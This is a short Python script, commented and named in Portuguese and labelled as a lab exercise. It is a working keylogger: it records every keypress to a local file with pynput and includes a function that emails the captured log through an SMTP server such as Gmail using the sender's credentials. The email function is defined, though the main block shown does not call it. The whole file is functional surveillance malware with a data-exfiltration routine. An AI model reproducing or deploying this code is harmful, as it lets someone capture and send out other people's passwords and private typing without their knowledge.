import smtplib
from email.message import EmailMessage
from pathlib import Path
from pynput import keyboard

log_path = Path("log_teclas_lab.txt")


def registrar_tecla(tecla):
    try:
        texto = tecla.char if tecla.char is not None else f"[{tecla.name}]"
    except AttributeError:
        texto = f"[{tecla}]"
    with log_path.open("a", encoding="utf-8") as f:
        f.write(texto)


def enviar_relatorio_teste(remetente, senha_app, destinatario, smtp_host="smtp.gmail.com", smtp_port=587):
    if not log_path.exists():
        return
    msg = EmailMessage()
    msg["Subject"] = "Laboratorio - Log de teclas (teste local)"
    msg["From"] = remetente
    msg["To"] = destinatario
    msg.set_content("Arquivo de log gerado em ambiente controlado de laboratorio.")
    msg.add_attachment(
        log_path.read_bytes(),
        maintype="text",
        subtype="plain",
        filename=log_path.name,
    )
    with smtplib.SMTP(smtp_host, smtp_port) as servidor:
        servidor.starttls()
        servidor.login(remetente, senha_app)
        servidor.send_message(msg)


if __name__ == "__main__":
    print("Gravando teclas em log_teclas_lab.txt. Pressione ESC para encerrar.")
    with keyboard.Listener(on_press=registrar_tecla) as listener:
        listener.join()